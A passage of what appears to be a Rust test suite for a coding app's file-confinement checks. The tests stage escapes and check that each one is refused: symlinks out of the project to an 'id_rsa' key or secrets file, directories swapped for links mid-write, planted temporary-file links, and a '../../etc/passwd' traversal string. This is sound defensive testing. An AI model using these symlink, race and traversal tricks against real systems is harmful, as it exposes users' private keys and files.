            "terminalThreadsOpen",
            "terminalDockOpen",
            "workflowRuns",
            "clipboardAllowedHosts",
            "disclosure.prompt_text",
        ] {
            write_setting(&store, key, "true").unwrap_or_else(|e| panic!("{key}: {e:?}"));
            assert_eq!(
                store.kv_get(key).expect("reading it back").as_deref(),
                Some("true"),
                "{key}"
            );
        }
    }

    #[test]
    fn a_path_outside_the_project_is_not_opened_without_confirmation() {
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = touch(&scratch(&sibling_dir).join("notes.txt"));

        let opened: RefCell<Vec<PathBuf>> = RefCell::new(Vec::new());
        let outcome = decide_and_open(
            &outside.display().to_string(),
            &project,
            // No home root: this asserts the project boundary on its own.
            None,
            false,
            |path: &Path| {
                opened.borrow_mut().push(path.to_path_buf());
                Ok(())
            },
        )
        .unwrap();

        assert_eq!(
            outcome,
            OpenOutcome::NeedsConfirmation {
                path: outside.display().to_string(),
                reason: "This path is outside the project and your home directory.".to_string(),
            }
        );
        // The claim that matters is not that it was classified: it is that nothing
        // reached the system opener before the user was asked.
        assert!(
            opened.borrow().is_empty(),
            "opened {:?} before asking",
            opened.borrow()
        );
    }

    #[test]
    fn a_symlink_pointing_out_of_the_project_is_treated_as_outside_it() {
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let secret = touch(&scratch(&sibling_dir).join("id_rsa"));
        // A real symlink, because the whole question is what the filesystem does with
        // it: by every textual test, the path handed in is inside the project.
        let link = project.join("key");
        std::os::unix::fs::symlink(&secret, &link).unwrap();

        let opened: RefCell<Vec<PathBuf>> = RefCell::new(Vec::new());
        let outcome = decide_and_open(
            &link.display().to_string(),
            &project,
            None,
            false,
            |path: &Path| {
                opened.borrow_mut().push(path.to_path_buf());
                Ok(())
            },
        )
        .unwrap();

        match outcome {
            OpenOutcome::NeedsConfirmation { path, reason } => {
                // The prompt shows the destination, not the link. Showing the link
                // would ask the user to approve the one string that does not say
                // where this goes.
                assert_eq!(path, secret.display().to_string());
                assert!(reason.contains("resolves to"), "{reason}");
            }
            other => panic!("a symlink out of the project was opened without asking: {other:?}"),
        }
        assert!(opened.borrow().is_empty());
    }

    #[test]
    fn a_path_inside_the_project_opens_without_asking() {
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let file = touch(&project.join("src").join("main.rs"));

        let opened: RefCell<Vec<PathBuf>> = RefCell::new(Vec::new());
        let outcome = decide_and_open(
            &file.display().to_string(),
            &project,
            None,
            false,
            |path: &Path| {
                opened.borrow_mut().push(path.to_path_buf());
                Ok(())
            },
        )
        .unwrap();

        assert_eq!(
            outcome,
            OpenOutcome::Opened {
                path: file.display().to_string()
            }
        );
        assert_eq!(*opened.borrow(), vec![file]);
    }

    #[test]
    fn a_path_in_the_home_directory_opens_without_asking() {
        let project_dir = tempfile::tempdir().unwrap();
        let home_dir = tempfile::tempdir().unwrap();
        let home = scratch(&home_dir);
        let file = touch(&home.join(".zshrc"));

        let opened: RefCell<Vec<PathBuf>> = RefCell::new(Vec::new());
        let outcome = decide_and_open(
            &file.display().to_string(),
            &scratch(&project_dir),
            Some(&home),
            false,
            |path: &Path| {
                opened.borrow_mut().push(path.to_path_buf());
                Ok(())
            },
        )
        .unwrap();

        assert_eq!(
            outcome,
            OpenOutcome::Opened {
                path: file.display().to_string()
            }
        );
        assert_eq!(*opened.borrow(), vec![file]);
    }

    #[test]
    fn a_confirmed_path_outside_the_project_is_opened() {
        // Without this the prompt would be a control that does nothing, which is worse
        // than not offering it at all.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let outside = touch(&scratch(&sibling_dir).join("crash.log"));

        let opened: RefCell<Vec<PathBuf>> = RefCell::new(Vec::new());
        let outcome = decide_and_open(
            &outside.display().to_string(),
            &scratch(&project_dir),
            None,
            true,
            |path: &Path| {
                opened.borrow_mut().push(path.to_path_buf());
                Ok(())
            },
        )
        .unwrap();

        assert_eq!(
            outcome,
            OpenOutcome::Opened {
                path: outside.display().to_string()
            }
        );
        assert_eq!(*opened.borrow(), vec![outside]);
    }

    #[test]
    fn a_path_that_no_longer_exists_is_reported_rather_than_ignored() {
        // A stale path in old scrollback is the common case. The click used to do
        // nothing at all, which from the outside is a slow open.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let gone = project.join("deleted.txt");

        let opened: RefCell<Vec<PathBuf>> = RefCell::new(Vec::new());
        let error = decide_and_open(
            &gone.display().to_string(),
            &project,
            None,
            false,
            |path: &Path| {
                opened.borrow_mut().push(path.to_path_buf());
                Ok(())
            },
        )
        .expect_err("a missing path reported success");

        assert_eq!(error.code, "no_such_path");
        assert!(error.message.contains("deleted.txt"), "{}", error.message);
        assert!(opened.borrow().is_empty());
    }

    #[test]
    fn a_sibling_directory_sharing_a_prefix_is_not_inside_the_project() {
        // `starts_with` on a `Path` is component-wise; on a string it is not, and
        // `/w/project-two` would then be inside `/w/project`.
        let workspace_dir = tempfile::tempdir().unwrap();
        let workspace = scratch(&workspace_dir);
        let project = workspace.join("project");
        let file = touch(&workspace.join("project-two").join("main.rs"));
        std::fs::create_dir_all(&project).unwrap();

        assert!(!contained_by(&file, &project, None));
    }

    #[test]
    fn a_slug_is_stable_safe_and_never_empty() {
        // The slug becomes a persisted profile id and a runtime id, so a name that
        // collapses to nothing must still produce something addressable.
        assert_eq!(slug("My Agent"), "my-agent");
        assert_eq!(slug("Gemini CLI 2.0"), "gemini-cli-2-0");
        assert_eq!(slug("  spaced  out  "), "spaced-out");
        assert_eq!(slug("../../etc/passwd"), "etc-passwd");
        assert_eq!(slug("!!!"), "agent");
        assert_eq!(slug(""), "agent");
        // Same input, same id: re-adding an agent must replace it rather than
        // accumulate duplicates.
        assert_eq!(slug("My Agent"), slug("my   agent"));
    }

    #[test]
    fn a_slug_contains_nothing_that_needs_escaping() {
        for name in ["A/B", "x\"y", "a b\tc", "Ünïcödé nàme", "..", "*"] {
            let s = slug(name);
            assert!(!s.is_empty(), "{name} produced an empty slug");
            assert!(
                s.chars()
                    .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-'),
                "{name} produced {s}"
            );
            assert!(
                !s.starts_with('-') && !s.ends_with('-'),
                "{name} produced {s}"
            );
        }
    }

    // ---------------------------------------------------- confined commands
    //
    // Real directories, real symlinks, and a real `git` against real repositories.
    // The question these answer is what the filesystem does with a path, which is not
    // a question a fixture can be asked.

    /// The entry names a listing returned, in the order it returned them.
    fn names(entries: &[DirEntry]) -> Vec<&str> {
        entries.iter().map(|e| e.name.as_str()).collect()
    }

    /// `git init`, or `None` when there is no git to run — in which case the caller
    /// returns early: what a listing says inside a repository cannot be observed
    /// without one.
    fn git_init(dir: &Path) -> Option<()> {
        match std::process::Command::new("git")
            .args(["init", "--quiet"])
            .current_dir(dir)
            .status()
        {
            Ok(status) => {
                assert!(status.success(), "git init failed in {}", dir.display());
                Some(())
            }
            Err(_) => None,
        }
    }

    /// One entry by name, which a test about per-entry flags needs where [`names`]
    /// answers for the listing as a whole.
    fn entry<'a>(entries: &'a [DirEntry], name: &str) -> &'a DirEntry {
        entries
            .iter()
            .find(|e| e.name == name)
            .unwrap_or_else(|| panic!("{name} is not in the listing: {:?}", names(entries)))
    }

    #[test]
    fn listing_a_directory_outside_the_project_is_refused_rather_than_returning_its_contents() {
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        touch(&outside.join("id_rsa"));

        // Listed first as its own project, so what follows is the boundary refusing
        // and not a directory that is empty, missing, or unreadable.
        let its_own =
            list_project_directory(Some(outside.display().to_string()), &outside, NO_WORKTREES)
                .expect("a directory could not be listed as its own project");
        assert_eq!(names(&its_own), vec!["id_rsa"]);

        let error =
            list_project_directory(Some(outside.display().to_string()), &project, NO_WORKTREES)
                .expect_err("a directory outside the project was listed");

        assert_eq!(error.code, "outside_project");
        assert!(
            error.message.contains(&outside.display().to_string()),
            "the refusal does not say which path it refused: {}",
            error.message
        );
    }

    #[test]
    fn a_symlinked_directory_leaving_the_project_is_not_listed_through_its_link_path() {
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        touch(&outside.join("id_rsa"));
        // A real symlink, because that is the whole question: by every textual test
        // the path being asked for is inside the project.
        let link = project.join("keys");
        std::os::unix::fs::symlink(&outside, &link).unwrap();

        let error =
            list_project_directory(Some(link.display().to_string()), &project, NO_WORKTREES)
                .expect_err("a symlink out of the project was followed");

        assert_eq!(error.code, "outside_project");
        // Named by destination, not by link: the link path is the one string in the
        // exchange that does not say where the listing would have gone.
        assert!(
            error.message.contains(&outside.display().to_string()),
            "the refusal does not name the destination: {}",
            error.message
        );
    }

    #[test]
    fn listing_a_directory_inside_the_project_still_returns_its_entries() {
        // The other half of the claim. A confinement that refused everything would
        // pass both tests above and break the file explorer.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        touch(&project.join("src").join("main.rs"));
        touch(&project.join("Cargo.toml"));

        // Directories first, then by name — asserted here because the sort is the
        // rest of what this function does.
        let root = list_project_directory(None, &project, NO_WORKTREES).unwrap();
        assert_eq!(names(&root), vec!["src", "Cargo.toml"]);

        let src = project.join("src").display().to_string();
        let nested = list_project_directory(Some(src), &project, NO_WORKTREES).unwrap();
        assert_eq!(names(&nested), vec!["main.rs"]);
    }

    #[test]
    fn an_entry_gitignore_hides_is_reported_as_ignored_rather_than_dropped() {
        // Dropping it server-side would make the tree lie about what is on disk, and
        // would leave the explorer's "show ignored" toggle nothing to show.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        if git_init(&project).is_none() {
            return;
        }
        std::fs::write(project.join(".gitignore"), "target/\nsecret.env\n").unwrap();
        touch(&project.join("target").join("debug").join("app"));
        touch(&project.join("secret.env"));
        touch(&project.join("src").join("main.rs"));
        touch(&project.join("Cargo.toml"));

        let root = list_project_directory(None, &project, NO_WORKTREES).unwrap();

        // Still listed — the flag is the whole point of not filtering. `.git` is in
        // the listing too, because this command reports rather than curates.
        assert_eq!(
            names(&root),
            vec![
                ".git",
                "src",
                "target",
                ".gitignore",
                "Cargo.toml",
                "secret.env"
            ]
        );
        assert!(entry(&root, "target").ignored, "target/ is gitignored");
        assert!(
            entry(&root, "secret.env").ignored,
            "secret.env is gitignored"
        );
        for kept in ["src", "Cargo.toml"] {
            assert!(!entry(&root, kept).ignored, "{kept} is not ignored");
        }
        // Hidden and ignored are separate facts: `.gitignore` is a dot-file git
        // tracks, and collapsing the two would badge every dot-file as ignored.
        let dotfile = entry(&root, ".gitignore");
        assert!(dotfile.hidden && !dotfile.ignored);
        // `.git` reads the same way — hidden, not ignored — which is the walker fact
        // `file-index` guards on its own side of the seam.
        let git_dir = entry(&root, ".git");
        assert!(git_dir.hidden && !git_dir.ignored);
    }

    #[test]
    fn every_entry_inside_an_ignored_directory_is_reported_ignored() {
        // Expanding `target/` used to draw every child in the tracked ink, because the
        // rule `target/` matches `target` and not `target/debug`. git's own semantics
        // are that nothing under an excluded directory can be re-included, so a
        // listing rooted inside one is ignored the whole way down.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        if git_init(&project).is_none() {
            return;
        }
        std::fs::write(project.join(".gitignore"), "target/\n").unwrap();
        touch(&project.join("target").join("debug").join("app"));
        touch(&project.join("target").join("CACHEDIR.TAG"));

        let target = project.join("target").display().to_string();
        let inside = list_project_directory(Some(target), &project, NO_WORKTREES).unwrap();

        assert_eq!(names(&inside), vec!["debug", "CACHEDIR.TAG"]);
        for e in &inside {
            assert!(
                e.ignored,
                "{} is inside an ignored directory and read as tracked",
                e.name
            );
        }
    }

    #[test]
    fn a_ripgrep_ignore_file_does_not_make_the_listing_claim_git_ignores_anything() {
        // `.ignore` is ripgrep's convention and git has never read one. A row drawn in
        // the "git forgets this" ink because of it — and withheld from the default
        // tree — is a statement about git that git does not make.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        if git_init(&project).is_none() {
            return;
        }
        std::fs::write(project.join(".ignore"), "vendor/\n").unwrap();
        touch(&project.join("vendor").join("lib.rs"));
        touch(&project.join("src").join("main.rs"));

        let root = list_project_directory(None, &project, NO_WORKTREES).unwrap();

        for e in &root {
            assert!(
                !e.ignored,
                "{} read as gitignored on the strength of a .ignore file",
                e.name
            );
        }
    }

    #[test]
    fn outside_a_git_repository_no_listing_entry_reads_as_ignored() {
        // A `.gitignore` with no repository around it is a claim git never makes.
        // `GitIgnores` has nothing to ask where there is no repository; the test holds
        // the seam between the two crates in place.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        std::fs::write(project.join(".gitignore"), "target/\n").unwrap();
        touch(&project.join("target").join("debug").join("app"));
        touch(&project.join("src").join("main.rs"));

        let root = list_project_directory(None, &project, NO_WORKTREES).unwrap();

        assert_eq!(names(&root), vec!["src", "target", ".gitignore"]);
        for e in &root {
            assert!(
                !e.ignored,
                "{} read as gitignored outside any repository",
                e.name
            );
        }
    }

    #[test]
    fn reading_a_file_outside_the_project_is_refused_rather_than_returning_its_contents() {
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let secret = outside.join("id_rsa");
        std::fs::write(&secret, "-----BEGIN OPENSSH PRIVATE KEY-----").unwrap();

        // Read first as its own project, so what follows is the boundary refusing and
        // not a file that is missing, empty, or unreadable.
        let its_own =
            read_project_text(secret.display().to_string(), &outside, NO_WORKTREES).unwrap();
        assert!(its_own.text.starts_with("-----BEGIN"));

        let error = read_project_text(secret.display().to_string(), &project, NO_WORKTREES)
            .expect_err("a file outside the project was read");

        assert_eq!(error.code, "outside_project");
        assert!(
            error.message.contains(&secret.display().to_string()),
            "the refusal does not say which path it refused: {}",
            error.message
        );
        assert!(
            !error.message.contains("BEGIN OPENSSH"),
            "the refusal carries the contents it refused to return: {}",
            error.message
        );
    }

    #[test]
    fn a_symlinked_file_leaving_the_project_is_not_read_through_its_link_path() {
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let secret = outside.join("id_rsa");
        std::fs::write(&secret, "-----BEGIN OPENSSH PRIVATE KEY-----").unwrap();
        // A real symlink, because that is the whole question: by every textual test
        // the path being asked for is a document inside the project.
        let link = project.join("notes.md");
        std::os::unix::fs::symlink(&secret, &link).unwrap();

        let error = read_project_text(link.display().to_string(), &project, NO_WORKTREES)
            .expect_err("a symlink out of the project was read through");

        assert_eq!(error.code, "outside_project");
        // Named by destination, not by link: the link path is the one string in the
        // exchange that does not say where the read would have gone.
        assert!(
            error.message.contains(&secret.display().to_string()),
            "the refusal does not name the destination: {}",
            error.message
        );
    }

    #[test]
    fn reading_a_document_inside_the_project_returns_its_text() {
        // The other half of the claim. A confinement that refused everything would
        // pass both tests above and break the viewer.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let doc = project.join("docs").join("ARCHITECTURE.md");
        std::fs::create_dir_all(doc.parent().unwrap()).unwrap();
        std::fs::write(&doc, "# Title\n\nBody — with an em dash.\n").unwrap();

        let read = read_project_text(doc.display().to_string(), &project, NO_WORKTREES).unwrap();

        assert_eq!(read.text, "# Title\n\nBody — with an em dash.\n");
        assert_eq!(read.path, doc.display().to_string());
        // Bytes, not characters: the em dash is three of them, so the count a viewer
        // shows is 35 and not the 33 a `chars()` would give.
        assert_eq!(read.bytes, 35);
        assert_eq!(read.text.chars().count(), 33);
    }

    #[test]
    fn a_file_over_the_cap_is_refused_by_size_rather_than_returned_in_part() {
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let big = project.join("dump.md");
        std::fs::write(&big, vec![b'x'; (MAX_TEXT_FILE + 1) as usize]).unwrap();

        let error = read_project_text(big.display().to_string(), &project, NO_WORKTREES)
            .expect_err("a file over the cap was read");

        assert_eq!(error.code, "file_too_large");
        // Both numbers, because "too large" without them is a refusal nobody can act
        // on — the file's own size and the limit it exceeded.
        assert!(
            error.message.contains(&(MAX_TEXT_FILE + 1).to_string())
                && error.message.contains(&MAX_TEXT_FILE.to_string()),
            "the refusal does not name both sizes: {}",
            error.message
        );
    }

    #[test]
    fn a_file_that_is_not_utf8_is_refused_rather_than_converted_with_replacement_characters() {
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let binary = project.join("notes.md");
        // Valid text, then a lone continuation byte: the case where a lossy conversion
        // would return something that looks like a document and is not one.
        std::fs::write(&binary, [b'#', b' ', b'T', b'i', b't', b'l', b'e', 0x9f]).unwrap();

        let error = read_project_text(binary.display().to_string(), &project, NO_WORKTREES)
            .expect_err("a file that is not text was returned as text");

        assert_eq!(error.code, "not_text");
        assert!(
            error.message.contains("offset 7"),
            "the refusal does not say where the text stops being text: {}",
            error.message
        );
    }

    #[test]
    fn a_directory_is_refused_by_the_reader_rather_than_failing_as_an_unreadable_file() {
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let dir = project.join("docs");
        std::fs::create_dir_all(&dir).unwrap();

        let error = read_project_text(dir.display().to_string(), &project, NO_WORKTREES)
            .expect_err("a directory was read as a file");

        assert_eq!(error.code, "not_a_file");
    }

    #[test]
    fn an_edit_saved_from_the_panel_is_the_bytes_that_are_on_disk_afterwards() {
        // The whole claim, end to end and against a real file: read it, change it,
        // write it, and read the bytes back with something that was not involved in
        // either. Anything weaker — asserting the command returned `Ok`, or reading it
        // back through `read_project_text` — is asserting that the module agrees with
        // itself.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let notes = project.join("docs").join("NOTES.md");
        std::fs::create_dir_all(notes.parent().unwrap()).unwrap();
        std::fs::write(&notes, "# Notes\n\nOne line.\n").unwrap();

        let read = read_project_text(notes.display().to_string(), &project, NO_WORKTREES).unwrap();
        let edited = "# Notes\n\nOne line — and an em dash.\n";

        let written = write_project_text(
            notes.display().to_string(),
            &read.text,
            edited,
            &project,
            NO_WORKTREES,
        )
        .unwrap();

        assert_eq!(std::fs::read_to_string(&notes).unwrap(), edited);
        assert_eq!(written.path, notes.display().to_string());
        // Bytes and not characters, the same distinction the reader draws: the em dash
        // is three of them.
        assert_eq!(written.bytes, edited.len() as u64);
        assert_eq!(written.bytes, 38);
        assert_eq!(edited.chars().count(), 36);
    }

    #[test]
    fn a_file_that_changed_on_disk_is_not_overwritten_by_an_edit_of_the_old_one() {
        // The data-loss case this check exists for: two writers, and the second one
        // holding a copy of the file from before the first one ran.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let file = project.join("main.rs");
        std::fs::write(&file, "fn main() {}\n").unwrap();

        let read = read_project_text(file.display().to_string(), &project, NO_WORKTREES).unwrap();
        // Somebody else — an editor, a `sed -i`, an agent — writes it in the meantime.
        std::fs::write(&file, "fn main() { println!(\"hello\"); }\n").unwrap();

        let error = write_project_text(
            file.display().to_string(),
            &read.text,
            "fn main() { todo!() }\n",
            &project,
            NO_WORKTREES,
        )
        .expect_err("an edit of a stale copy was written over the newer file");

        assert_eq!(error.code, "changed_on_disk");
        assert!(
            error.message.contains("Nothing was written"),
            "the refusal does not say the file was left alone: {}",
            error.message
        );
        // And it was not: the newer file is still what the other writer left.
        assert_eq!(
            std::fs::read_to_string(&file).unwrap(),
            "fn main() { println!(\"hello\"); }\n"
        );
    }

    #[test]
    fn a_change_that_kept_the_file_the_same_size_is_still_caught() {
        // The reason `expected` is the text rather than the byte count it would have
        // been cheapest to send. A one-character substitution is the most likely edit
        // there is, and a length check waves every one of them through.
        let project_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let file = project.join("config.toml");
        std::fs::write(&file, "port = 8080\n").unwrap();

        let read = read_project_text(file.display().to_string(), &project, NO_WORKTREES).unwrap();
        std::fs::write(&file, "port = 9090\n").unwrap();
        assert_eq!(std::fs::metadata(&file).unwrap().len(), read.bytes);

        let error = write_project_text(
            file.display().to_string(),
            &read.text,
            "port = 1234\n",
            &project,
            NO_WORKTREES,
        )
        .expect_err("a same-size change on disk was overwritten");

        assert_eq!(error.code, "changed_on_disk");
        assert_eq!(std::fs::read_to_string(&file).unwrap(), "port = 9090\n");
    }

    #[test]
    fn writing_a_file_outside_the_project_is_refused_by_the_same_boundary_that_reads_one() {
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let config = outside.join("id_rsa");
        std::fs::write(&config, "-----BEGIN OPENSSH PRIVATE KEY-----").unwrap();

        let error = write_project_text(
            config.display().to_string(),
            "-----BEGIN OPENSSH PRIVATE KEY-----",
            "overwritten",
            &project,
            NO_WORKTREES,
        )
        .expect_err("a file outside the project was written");

        assert_eq!(error.code, "outside_project");
        assert_eq!(
            std::fs::read_to_string(&config).unwrap(),
            "-----BEGIN OPENSSH PRIVATE KEY-----"
        );
    }

    #[test]
    fn a_symlink_leaving_the_project_is_not_written_through_its_link_path() {
        // The read has this test and the write needs its own: a boundary that refuses a
        // link on the way in and follows it on the way out is worse than one that does
        // neither, because the tree it lists is then not the tree it edits.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let target = outside.join("secrets.env");
        std::fs::write(&target, "TOKEN=1\n").unwrap();
        let link = project.join("notes.md");
        std::os::unix::fs::symlink(&target, &link).unwrap();

        let error = write_project_text(
            link.display().to_string(),
            "TOKEN=1\n",
            "TOKEN=2\n",
            &project,
            NO_WORKTREES,
        )
        .expect_err("a symlink out of the project was written through");

        assert_eq!(error.code, "outside_project");
        assert!(
            error.message.contains(&target.display().to_string()),
            "the refusal does not name the destination: {}",
            error.message
        );
        assert_eq!(std::fs::read_to_string(&target).unwrap(), "TOKEN=1\n");
    }

    /// The names in a directory, for "nothing was created here".
    #[cfg(any(target_os = "macos", target_os = "linux"))]
    fn names_in(dir: &Path) -> Vec<std::ffi::OsString> {
        let mut names: Vec<_> = std::fs::read_dir(dir)
            .unwrap()
            .map(|entry| entry.unwrap().file_name())
            .collect();
        names.sort();
        names
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_parent_swapped_for_a_link_after_the_check_does_not_move_the_write_outside() {
        // The sequence a check by path cannot see: `src` is where it should be when it
        // is looked at, and is a link to somewhere else by the time anything is created.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let src = project.join("src");
        std::fs::create_dir_all(&src).unwrap();
        let target = src.join("main.rs");
        std::fs::write(&target, "fn main() {}\n").unwrap();
        std::fs::write(outside.join("main.rs"), "theirs\n").unwrap();

        let refused = replace_beside_after(
            &target,
            "fn main() { todo!() }\n",
            None,
            None,
            &|dir, _| inside_project(dir, &project, NO_WORKTREES),
            |_| {
                std::fs::rename(&src, project.join("src.old")).unwrap();
                std::os::unix::fs::symlink(&outside, &src).unwrap();
            },
        );

        assert_eq!(
            names_in(&outside),
            ["main.rs"],
            "something was created outside the project"
        );
        assert_eq!(
            std::fs::read_to_string(outside.join("main.rs")).unwrap(),
            "theirs\n",
            "a file outside the project was replaced"
        );
        let refused = refused.expect_err("a write through a swapped parent was reported done");
        assert!(
            refused.message.contains("Nothing was written"),
            "{refused:?}"
        );
        assert_eq!(
            std::fs::read_to_string(project.join("src.old/main.rs")).unwrap(),
            "fn main() {}\n"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn an_ancestor_swapped_for_a_link_after_the_check_does_not_move_the_write_outside() {
        // One level up, where refusing to follow a link at the last name does nothing:
        // `app/src` is a real directory both before and after, and a different one.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let app = project.join("app");
        std::fs::create_dir_all(app.join("src")).unwrap();
        std::fs::create_dir_all(outside.join("src")).unwrap();
        let target = app.join("src/main.rs");
        std::fs::write(&target, "fn main() {}\n").unwrap();

        let refused = replace_beside_after(
            &target,
            "fn main() { todo!() }\n",
            None,
            None,
            &|dir, _| inside_project(dir, &project, NO_WORKTREES),
            |_| {
                std::fs::rename(&app, project.join("app.old")).unwrap();
                std::os::unix::fs::symlink(&outside, &app).unwrap();
            },
        );

        assert!(
            names_in(&outside.join("src")).is_empty(),
            "something was created outside the project"
        );
        let refused = refused.expect_err("a write through a swapped ancestor was reported done");
        assert!(
            refused
                .message
                .contains(&outside.join("src").display().to_string()),
            "the refusal does not say where the directory now is: {refused:?}"
        );
        assert_eq!(
            std::fs::read_to_string(project.join("app.old/src/main.rs")).unwrap(),
            "fn main() {}\n"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_notebooks_directory_swapped_for_a_link_after_the_check_is_not_written_through() {
        // The notebook's own rule, asked a second time of the directory the write holds.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let tervin = project.join(".tervin");
        std::fs::create_dir_all(tervin.join("notebooks")).unwrap();
        std::fs::create_dir_all(outside.join("notebooks")).unwrap();
        let target = tervin_directory_inside(
            &project,
            &tervin.join("notebooks/setup.md"),
            "notebooks/setup.md",
            NOTEBOOK_SAVE,
        )
        .unwrap();

        let refused = replace_beside_after(
            &target,
            "# Setup\n",
            None,
            None,
            &|dir, _| inside_tervin(&project, dir),
            |_| {
                std::fs::rename(&tervin, project.join(".tervin.old")).unwrap();
                std::os::unix::fs::symlink(&outside, &tervin).unwrap();
            },
        );

        assert!(
            names_in(&outside.join("notebooks")).is_empty(),
            "a notebook was written outside the project"
        );
        refused.expect_err("a notebook written through a swapped .tervin was reported saved");
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_temporary_file_that_is_already_a_planted_link_is_refused_rather_than_written_through() {
        // **The guarantee, not the convenience.** The temporary name carries a fresh uuid,
        // so no repository can commit a link at it; that holds only while the name stays
        // unguessable. The exclusive, no-follow create is what holds whatever chose the
        // name, and the only way to exercise it is a link at the exact name this save is
        // about to create, which is what the seam hands over. A link at any other name
        // passes whether or not the create is exclusive. Moved here from
        // `tests/spec_paths_and_identity.rs` with the Spec save's own `replace_file`.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let specs = project.join(".tervin/specs");
        std::fs::create_dir_all(&specs).unwrap();
        let victim = outside.join("victim.txt");
        std::fs::write(&victim, "the user's own file").unwrap();
        let destination = specs.join("demo.md");

        let refused = replace_beside_after(
            &destination,
            "SPEC TEXT WRITTEN BY TERVIN",
            None,
            None,
            &|dir, _| inside_tervin(&project, dir),
            |temp| std::os::unix::fs::symlink(&victim, temp).unwrap(),
        );

        refused.expect_err("a temporary name that was already a planted link was written through");
        assert_eq!(
            std::fs::read_to_string(&victim).unwrap(),
            "the user's own file",
            "the write followed a link at the temporary name it chose"
        );
        assert!(
            std::fs::symlink_metadata(&destination).is_err(),
            "the refused write still produced a spec file"
        );
    }

    /// A plan authorised in `<project>/plans`, a file of the same name somewhere else,
    /// and the root the authorisation chose.
    #[cfg(any(target_os = "macos", target_os = "linux"))]
    fn authorised_plan_and_a_decoy(project: &Path, outside: &Path) -> (PathBuf, PathBuf, PathBuf) {
        let plans = project.join("plans");
        std::fs::create_dir_all(&plans).unwrap();
        let plan = plans.join("proposal.md");
        std::fs::write(&plan, "# Ours\n").unwrap();
        let decoy = outside.join("proposal.md");
        std::fs::write(&decoy, "private\n").unwrap();
        let (target, root) =
            authorised_plan(&plan.display().to_string(), project, &[], &[]).unwrap();
        assert_eq!(
            read_inside_after(&target, &|d| d.starts_with(&root), || {}).unwrap(),
            "# Ours\n"
        );
        (plans, target, root)
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_plans_directory_swapped_for_a_link_after_authorisation_is_not_read_through() {
        // Round 3's W2, first half: `plans` is renamed away and a link to somewhere
        // private left in its place once the plan has been authorised.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let (plans, target, root) = authorised_plan_and_a_decoy(&project, &outside);

        let read = read_inside_after(&target, &|dir| dir.starts_with(&root), || {
            std::fs::rename(&plans, project.join("plans.old")).unwrap();
            std::os::unix::fs::symlink(&outside, &plans).unwrap();
        });

        assert!(
            read.is_err(),
            "a file outside the project was read into the plan view: {read:?}"
        );
    }

    #[cfg(any(target_os = "macos", target_os = "linux"))]
    #[test]
    fn a_plan_file_swapped_for_a_link_after_authorisation_is_not_read_through() {
        // W2's second half: the directory stays and the file itself becomes a link.
        let project_dir = tempfile::tempdir().unwrap();
        let sibling_dir = tempfile::tempdir().unwrap();
        let project = scratch(&project_dir);
        let outside = scratch(&sibling_dir);
        let (_plans, target, root) = authorised_plan_and_a_decoy(&project, &outside);

        let read = read_inside_after(&target, &|dir| dir.starts_with(&root), || {
            std::fs::remove_file(&target).unwrap();
